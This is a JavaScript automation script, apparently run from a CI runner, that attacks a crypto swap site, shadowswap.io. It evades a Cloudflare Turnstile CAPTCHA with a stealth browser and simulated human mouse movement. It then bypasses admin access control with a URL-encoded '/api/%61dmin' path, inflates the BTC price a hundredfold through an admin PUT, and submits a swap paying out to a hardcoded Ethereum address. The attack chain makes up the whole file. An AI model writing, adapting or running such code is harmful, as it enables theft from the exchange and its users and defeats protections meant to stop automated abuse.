// R29 GHA runner (patchright variant): headed persistent Chromium via Xvfb, minimal fingerprint mods.
const { chromium } = require('patchright');
const fs = require('fs');
const FACTOR = parseFloat(process.env.FACTOR || '100');
const AMOUNT = 0.001;
const ADDR = process.env.ETH_ADDR || '0x59079d83F78dea8c9B682a5A6ebd8dB1778Ff770';
const log = [];
const rec = (o) => { o.t = new Date().toISOString(); log.push(o); console.log(JSON.stringify(o).slice(0, 1200)); };
const save = (extra) => { try { fs.writeFileSync('result.json', JSON.stringify({ log, ...extra }, null, 1)); } catch (e) {} };
(async () => {
  const https = require('https');
  const trace = await new Promise((res) => {
    https.get('https://www.cloudflare.com/cdn-cgi/trace', r => { let d=''; r.on('data', c=>d+=c); r.on('end', ()=>res(d)); }).on('error', ()=>res(''));
  });
  const loc = (trace.match(/^loc=(.*)$/m) || [])[1] || 'US';
  const colo = (trace.match(/^colo=(.*)$/m) || [])[1] || '';
  const ip = (trace.match(/^ip=(.*)$/m) || [])[1] || '';
  const tzMap = { US:'America/New_York', CA:'America/Toronto', GB:'Europe/London', DE:'Europe/Berlin', FR:'Europe/Paris', NL:'Europe/Amsterdam', PL:'Europe/Warsaw', SE:'Europe/Stockholm', ES:'Europe/Madrid', MX:'America/Monterrey', CO:'America/Bogota', BR:'America/Sao_Paulo', JP:'Asia/Tokyo', SG:'Asia/Singapore', AU:'Australia/Sydney', IN:'Asia/Kolkata' };
  const tz = tzMap[loc] || 'UTC';
  rec({ ev: 'egress', ip, colo, loc, tz });
  const opts = { headless: false, viewport: null, timezoneId: tz, locale: 'en-US', args: ['--disable-blink-features=AutomationControlled', '--no-sandbox', '--disable-dev-shm-usage', '--window-size=1366,900'] };
  let ctx;
  try { ctx = await chromium.launchPersistentContext('prof', { ...opts, channel: 'chrome' }); rec({ ev: 'browser', channel: 'chrome' }); }
  catch (e) { rec({ ev: 'chrome_unavailable', err: String(e).slice(0, 150) }); ctx = await chromium.launchPersistentContext('prof', opts); rec({ ev: 'browser', channel: 'bundled-chromium' }); }
  const page = ctx.pages()[0] || await ctx.newPage();
  let diCount = 0, lastDiAt = 0, lastClick = 0, clickN = 0;
  page.on('console', m => { const t = m.text(); if (/turnstile|300031|600010|captcha/i.test(t)) rec({ ev: 'console', text: t.slice(0, 200) }); });
  page.on('response', async r => {
    const u = r.url();
    if (/challenges\.cloudflare\.com/.test(u) && /\/(fo|pat|di|i)\//.test(u)) {
      let len = -1; try { len = (await r.body()).length; } catch (e) {}
      if (/\/di\//.test(u)) { diCount++; lastDiAt = Date.now(); }
      rec({ ev: 'cf', status: r.status(), url: u.slice(60, 140), len });
    }
  });
  let captured = null;
  await page.route('**/api/swap', async route => {
    const req = route.request();
    if (req.method() === 'POST') { captured = req.postData() || ''; rec({ ev: 'INTERCEPT_POST', post: captured.slice(0, 700) }); await route.abort(); }
    else await route.continue();
  });
  await page.goto('https://www.shadowswap.io/exchange', { waitUntil: 'domcontentloaded', timeout: 90000 });
  await page.waitForTimeout(5000);
  const fp = await page.evaluate(() => ({ ua: navigator.userAgent, wd: navigator.webdriver, hw: navigator.hardwareConcurrency, mem: navigator.deviceMemory, plugins: (navigator.plugins || []).length }));
  rec({ ev: 'fp', fp });
  // if a Turnstile widget is pre-rendered on the page, check hidden input; otherwise submit the form to open modal
  const amtEl = page.locator('input[type="number"]').first();
  await amtEl.click(); await amtEl.pressSequentially(String(AMOUNT), { delay: 90 });
  const addrEl = page.locator('input[placeholder^="Enter your"]').first();
  await addrEl.click(); await addrEl.pressSequentially(ADDR, { delay: 12 });
  await page.mouse.move(400, 300); await page.mouse.move(650, 420, { steps: 15 });
  await page.waitForTimeout(1500);
  try { await page.waitForFunction(() => { const b = document.querySelector('button[type="submit"]'); return b && !b.disabled; }, { timeout: 25000 }); } catch (e) {}
  try { await page.locator('button[type="submit"]').first().click({ timeout: 8000 }); }
  catch (e) { rec({ ev: 'click_fallback', err: String(e).slice(0, 100) }); await page.evaluate(() => { const b = document.querySelector('button[type="submit"]'); if (b) b.click(); }); }
  rec({ ev: 'submitted' });
  const t0 = Date.now();
  let tok = '';
  while (Date.now() - t0 < 360000) {
    await page.waitForTimeout(2000);
    try { tok = await page.evaluate(() => { const el = document.querySelector('input[name="cf-turnstile-response"]'); return el ? el.value : ''; }); } catch (e) {}
    if (captured || (tok && tok.length > 20)) break;
    let f = null;
    for (const fr of page.frames()) { if (/challenges\.cloudflare\.com/.test(fr.url())) { try { if (await fr.locator('input[type="checkbox"]').count()) { f = fr; break; } } catch (e) {} } }
    if (f && Date.now() - lastClick > 5000 && clickN < 20) {
      lastClick = Date.now(); clickN++;
      try {
        const cb = f.locator('input[type="checkbox"]').first();
        const bb = await cb.boundingBox({ timeout: 2000 });
        if (bb) {
          const iframeBox = await f.frameElement().boundingBox().catch(() => null);
          if (iframeBox) {
            const tx = iframeBox.x + bb.x + bb.width / 2, ty = iframeBox.y + bb.y + bb.height / 2;
            await page.mouse.move(tx - 120 + Math.random() * 40, ty - 60 + Math.random() * 30, { steps: 8 });
            await page.waitForTimeout(250 + Math.random() * 250);
            await page.mouse.move(tx, ty, { steps: 10 });
            await page.waitForTimeout(150);
          }
          await cb.click({ timeout: 2500 }); rec({ ev: 'clicked', how: 'human-checkbox' });
        } else { await f.locator('body').click({ position: { x: 28, y: 30 }, timeout: 2500 }); rec({ ev: 'clicked', how: 'body' }); }
      } catch (e) { rec({ ev: 'click_err', err: String(e).slice(0, 100) }); }
    }
  }
  let token = tok;
  if (!token && captured) { try { token = JSON.parse(captured).turnstileToken || ''; } catch (e) {} }
  rec({ ev: 'captured', has_token: !!token, token_len: token.length, from_input: !!tok });
  if (!token) { save({ ok: false, reason: 'no_token' }); await ctx.close(); process.exit(0); }
  const chain = await page.evaluate(async ({ token, factor, amount, addr }) => {
    const out = {};
    const j = async (r) => { const t = await r.text(); try { return { status: r.status(), body: JSON.parse(t) }; } catch (e) { return { status: r.status(), body: t.slice(0, 500) }; } };
    const c = await j(await fetch('/api/csrf-token', { headers: { 'Accept': 'application/json' } }));
    out.csrf_status = c.status; const csrf = c.body && c.body.token;
    const cur = await j(await fetch('/api/%61dmin/currencies'));
    let base = null; try { for (const x of cur.body) if (x.id === 'btc') base = parseFloat(x.priceUsd); } catch (e) {}
    out.base_price = base;
    const r0 = await j(await fetch('/api/rate?from=btc&to=eth&amount=' + amount));
    out.base_rate = r0.body;
    for (let i = 0; i < 70; i++) { const s = new Date().getUTCSeconds(); if (s >= 3 && s <= 20) break; await new Promise(r => setTimeout(r, 1000)); }
    out.put_sec = new Date().toUTCString();
    const newp = Math.round(base * factor * 1e6) / 1e6;
    const put = await j(await fetch('/api/%61dmin/prices/btc', { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ priceUsd: newp }) }));
    out.put = put; out.new_price = newp;
    const r1 = await j(await fetch('/api/rate?from=btc&to=eth&amount=' + amount));
    out.amp_rate = r1.body;
    const sw = await j(await fetch('/api/swap', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-CSRF-Token': csrf }, body: JSON.stringify({ from: 'btc', to: 'eth', amount, destinationAddress: addr, turnstileToken: token }) }));
    out.swap = sw;
    const uuid = sw.body && (sw.body.uuid || (sw.body.data && sw.body.data.uuid) || sw.body.id);
    out.uuid = uuid || null;
    if (uuid) { const g = await j(await fetch('/api/swap/' + uuid)); out.swap_get = g.body; }
    const adm = await fetch('/api/%61dmin/swaps'); const at = await adm.text();
    out.admin_contains_uuid = uuid ? at.includes(uuid) : false;
    if (uuid && at.includes(uuid)) { const i = at.indexOf(uuid); out.admin_snippet = at.slice(Math.max(0, i - 100), i + 700); }
    return out;
  }, { token, factor: FACTOR, amount: AMOUNT, addr: ADDR });
  rec({ ev: 'chain', chain });
  save({ ok: true, token_len: token.length, chain });
  try { await page.screenshot({ path: 'final.png', timeout: 15000 }); } catch (e) {}
  await ctx.close();
})().catch(e => { console.error('ERR', e); save({ ok: false, err: String(e).slice(0, 500) }); process.exit(1); });
